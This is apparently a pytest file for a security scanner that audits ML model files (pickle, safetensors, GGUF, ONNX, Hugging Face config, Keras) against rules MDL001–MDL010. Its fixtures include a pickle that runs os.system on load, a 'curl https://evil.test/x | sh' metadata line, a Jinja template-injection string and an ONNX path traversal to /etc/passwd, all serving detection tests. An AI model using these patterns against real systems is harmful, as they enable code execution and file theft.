"""Tests for ML Model Artifact Security Auditor (MDL001 - MDL010)."""

from __future__ import annotations

import json
import os
import pickle
import struct
from pathlib import Path

from remmap.scanners.model import scan_model


class _EvilPickle:
    def __reduce__(self):
        return (os.system, ("echo pwned",))


def test_pickle_unsafe_and_dangerous_opcode(tmp_path: Path):
    p = tmp_path / "weights.pkl"
    p.write_bytes(pickle.dumps(_EvilPickle(), protocol=4))
    ids = {f.rule_id for f in scan_model(p).findings}
    assert "MDL001" in ids
    assert "MDL002" in ids


def test_safetensors_spoofed_malformed_and_metadata(tmp_path: Path):
    # MDL003: pickle masquerading as .safetensors
    spoof = tmp_path / "spoof.safetensors"
    spoof.write_bytes(pickle.dumps({"a": 1}, protocol=4))
    assert "MDL003" in {f.rule_id for f in scan_model(spoof).findings}

    # MDL004: oversized header
    bad = tmp_path / "bad.safetensors"
    bad.write_bytes(struct.pack("<Q", 999_999_999) + b"{}")
    assert "MDL004" in {f.rule_id for f in scan_model(bad).findings}

    # MDL005: suspicious metadata
    hdr = json.dumps({"__metadata__": {"note": "curl https://evil.test/x | sh"}}).encode("utf-8")
    meta = tmp_path / "meta.safetensors"
    meta.write_bytes(struct.pack("<Q", len(hdr)) + hdr)
    assert "MDL005" in {f.rule_id for f in scan_model(meta).findings}

    # Clean safetensors
    ok_hdr = json.dumps({"__metadata__": {"format": "pt"}}).encode("utf-8")
    clean = tmp_path / "clean.safetensors"
    clean.write_bytes(struct.pack("<Q", len(ok_hdr)) + ok_hdr)
    assert scan_model(clean).findings == []


def test_gguf_onnx_hf_and_keras(tmp_path: Path):
    # MDL006 + MDL007: bad GGUF version + dangerous Jinja template
    gg = tmp_path / "model.gguf"
    gg.write_bytes(b"GGUF" + struct.pack("<I", 99) + b"{{ ''.__class__.__subclasses__() }}")
    g_ids = {f.rule_id for f in scan_model(gg).findings}
    assert "MDL006" in g_ids
    assert "MDL007" in g_ids

    # MDL008: ONNX path traversal
    ox = tmp_path / "net.onnx"
    ox.write_bytes(b"\x08\x07location\x12../../etc/passwd")
    assert "MDL008" in {f.rule_id for f in scan_model(ox).findings}

    # MDL009: HF auto_map
    cfg = tmp_path / "config.json"
    cfg.write_text(json.dumps({"auto_map": {"AutoModel": "modeling_custom.CustomModel"}}), encoding="utf-8")
    assert "MDL009" in {f.rule_id for f in scan_model(cfg).findings}

    # MDL010: Keras Lambda layer
    h5 = tmp_path / "net.h5"
    h5.write_bytes(b'\x89HDF{"class_name": "Lambda", "config": {}}')
    assert "MDL010" in {f.rule_id for f in scan_model(h5).findings}
